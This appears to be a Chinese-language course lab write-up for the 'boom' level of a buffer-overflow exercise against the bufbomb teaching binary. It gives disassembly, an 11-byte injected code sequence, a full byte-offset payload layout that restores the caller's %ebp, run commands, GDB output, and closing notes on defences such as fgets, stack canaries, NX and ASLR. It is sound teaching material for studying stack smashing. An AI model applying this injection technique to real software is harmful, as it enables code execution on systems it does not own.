# boom（扩展）：怎样让 getbuf 像正常返回一样把 cookie 交给 test？

[实验五](../实验五.pdf)的 Level 4 要求 `getbuf` 看起来像正常返回一样，让 `test` 收到 `val == cookie`，并继续执行自己的检查。smoke、fizz、bang、rumble 最后都不回到调用者；boom 必须把返回地址、调用者的 `%ebp` 和栈位置一起恢复。命令都在 `labs/lab05` 目录运行。

## test 在 getbuf 返回后检查哪两样东西

```sh
objdump -M att --no-show-raw-insn --disassemble=test materials/bufbomb
```

```asm
08049571 <test>:
 8049571: push   %ebp
 8049572: mov    %esp,%ebp
 8049574: sub    $0x18,%esp
 8049577: call   80499c8 <uniqueval>
 804957c: mov    %eax,-0x10(%ebp)
 804957f: call   8049c3e <getbuf>
 8049584: mov    %eax,-0xc(%ebp)
 8049587: call   80499c8 <uniqueval>
 804958c: mov    %eax,%edx
 804958e: mov    -0x10(%ebp),%eax
 8049591: cmp    %eax,%edx
 8049593: je     80495a7 <test+0x36>
 ...
 80495a7: mov    -0xc(%ebp),%edx
 80495aa: mov    0x804d1a0,%eax
 80495af: cmp    %eax,%edx
 80495b1: jne    80495d5 <test+0x64>
 ...
 80495b6: push   -0xc(%ebp)
 80495b9: push   $0x804b159
 80495be: call   8049060 <printf@plt>
 ...
 80495c9: push   $0x4
 80495cb: call   8049dbb <validate>
 ...
80495ea: ret
```

`test` 用 `push %ebp; mov %esp,%ebp; sub $0x18,%esp` 建立自己的帧。它先调用 `uniqueval` 并把结果存到 `-0x10(%ebp)` 的 `local`；接着在 `0x804957f` 调用 `getbuf`，**调用后应回到 `0x8049584`**，把 `%eax` 存到 `-0xc(%ebp)` 的 `val`。然后它再次调用 `uniqueval`，把新结果放进 `%edx`，把 `local` 读回 `%eax`，再 `cmp %eax,%edx` 比较：不相等就跳到 `0x8049595` 附近的 `Sabotaged!` 分支；相等才在 `0x80495a7` 检查 `val`。

第二次检查把 `val` 读进 `%edx`，把 `0x804d1a0` 处的 cookie 读进 `%eax`，`cmp %eax,%edx` 后 `jne 0x80495d5` 跳到 `Dud` 分支；相等才会把 `val` 和外层格式串 `0x804b159` 的 `"Boom!: getbuf returned 0x%x\n"` 传给 `printf`，再用参数 4 调 `validate`。这意味着只把 `%eax` 写成 cookie 还不够：`test` 还得能继续用它自己的 `%ebp` 访问 `-0x10` 和 `-0xc` 两个局部变量，`uniqueval` 的两次结果也必须相等。`uniqueval` 用进程号作为种子，同一进程两次会得到同一值；换进程数值会变，所以这里不把它当成固定常数。

## 恢复调用者的 `%ebp`

`getbuf` 的栈帧仍和 smoke 那关一样：缓冲区首字节在 `$ebp-0x67`，保存的旧 `%ebp` 在 `$ebp`，返回地址在 `$ebp+4`。这次缓冲区首地址是 `0x55683359`，调用者 `test` 原来的 `%ebp` 是 `0x556833e0`；这两个值来自这次默认 userid 的构建。

`getbuf` 结尾的 `leave` 会执行 `mov %ebp,%esp; pop %ebp`。它把 `$ebp` 处的四个字节当作旧的 `%ebp` 弹出。前几关不恢复这个槽也没关系，因为最后的函数都直接 `exit`；boom 要回到 `test`，就必须在这个槽里写回原来的调用者 `%ebp = 0x556833e0`，小端字节是 `e0 33 68 55`。如果还留着 `0x41414141` 或 `0x90909090`，下一条 `mov %eax,-0xc(%ebp)` 就会写向无效地址，后面的 `uniqueval` 也无从读起。

## 用一段代码设置返回值并回到 0x8049584

`saved %ebp` 之后、偏移 107 的四个字节还是返回地址。这次要把它写成缓冲区首地址 `0x55683359`，让 `ret` 先跳到缓冲区里的机器码。代码在偏移 0 开始：

```text
b8 7e d1 64 6a        mov $0x6a64d17e,%eax
68 84 95 04 08        push $0x08049584
c3                    ret
```

第一条 `b8` 把 cookie 放进 `%eax`——这正是 `test` 在 `0x8049584` 之后会存进 `val` 的返回值。接着 `push` 把 `0x08049584` 压栈，最后的 `ret` 把它弹出到 `%eip`。`0x08049584` 是 `test` 里 `call getbuf` 的下一条指令，也就是“正常返回”应落到的地方；`%esp` 也正好回到 `getbuf` 返回后的位置。所以 `test` 会继续执行 `mov %eax,-0xc(%ebp)`，把刚设置的 cookie 当成 `getbuf` 的返回值。

完整输入按偏移排列：

| 偏移 | 内容 |
|---:|---|
| 0–10 | 上面的 11 字节代码 |
| 11–102 | `0x90`（NOP），填到保存的 `%ebp` 前 |
| 103–106 | `e0 33 68 55`，恢复调用者 `%ebp = 0x556833e0` |
| 107–110 | `59 33 68 55`，返回到缓冲区首地址 `0x55683359` |

[make_payload.py](make_payload.py) 在推完之后再看即可：`code = b"\xb8" + little_endian(args.cookie) + push(TEST_RETURN) + b"\xc3"`，也就是上表偏移 0–10 的三条指令；随后 `payload = fill_to(code, OFFSET_TO_SAVED_EBP)`，再写入 `args.caller_ebp` 和 `args.buffer_address`。这里的绝对地址都属于本次默认 userid 的构建，换构建或换 userid 时要重新检查。

## 用原程序确认

```sh
make -B build/t05-boom.hex
materials/hex2raw < build/t05-boom.hex > /tmp/lab05-boom.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-boom.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Boom!: getbuf returned 0x6a64d17e
VALID
NICE JOB!
exit=0
```

`Boom!` 行说明两次 `uniqueval` 相等且 `val == cookie`；`VALID` 和 `NICE JOB!` 说明 `validate(4)` 被调用。只看 `%eax` 或只看退出码都不够：失败分支也可能以 0 退出。

## 在 GDB 里看 `%ebp`、返回地址和 `uniqueval` 的两次结果

```gdb
set pagination off
break *0x8049c50
break *0x8049584
break *0x8049591
run -u 20241003223 < /tmp/lab05-boom.raw
x/2wx $ebp
continue
p/x $eax
p/x $ebp
x/wx $ebp-0x10
continue
p/x $edx
p/x $eax
continue
```

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c0 <_reserved+1033152>:	0x556833e0	0x55683359
Breakpoint 2, 0x08049584 in test ()
$1 = 0x6a64d17e
$2 = 0x556833e0
0x556833d0 <_reserved+1033168>:	0x002b6484
Breakpoint 3, 0x08049591 in test ()
$3 = 0x2b6484
$4 = 0x2b6484
```

第一处 `$ebp = 0x556833c0`，从 `$ebp` 起两个四字节是保存的 `%ebp = 0x556833e0` 和返回地址 `0x55683359`。第二处已经回到 `test` 的 `0x8049584`：`%eax` 是 cookie，`%ebp` 恢复为 `0x556833e0`，而且 `-0x10(%ebp)` 里的 `local` 还在。第三处 `%edx` 和 `%eax` 都等于这个 `local` 值，随后的比较不会进入 `Sabotaged!` 分支。`local` 的值来自 `uniqueval`，会随进程变化；这里显示的是那一次断点的实际值。

## 为什么不能只让 `%eax` 等于 cookie

`test` 后面还要用 `%ebp` 访问 `-0xc` 和 `-0x10`。如果偏移 103 仍是普通填充，`getbuf` 的 `leave` 会把垃圾值弹进 `%ebp`，`0x8049584` 的 `mov %eax,-0xc(%ebp)` 就落到无效地址；即使没有立刻崩溃，下一次 `uniqueval` 的比较结果也不可靠。因此本关的“返回值正确”必须连同调用者的帧和返回位置一起恢复，才称得上 `getbuf` 正常返回。

从防守看，`getbuf` 仍调用了不检查长度的 `Gets`。题目里的 `volatile int local` 只是程序自己保存一个前后比较的值，不是编译器插入的栈金丝雀，也不能阻止越界写。把 `Gets` 换成 `fgets` 并检查长度可以直接挡住；栈金丝雀能在函数返回前发现旧的 `%ebp` 和返回地址被改写；去掉缓冲区所在的 `rwxp` 映射的 `PROT_EXEC` 能阻止在栈上执行这段机器码；PIE 和 ASLR 会让写死的绝对地址失效。它们各自挡住一个环节，不能只凭“返回值看起来正确”判断安全。

[源码](make_payload.py) · [配套说明](../details/t05-boom.md) · [上题](../t04-rumble/README.md) · [实验目录](../README.md)
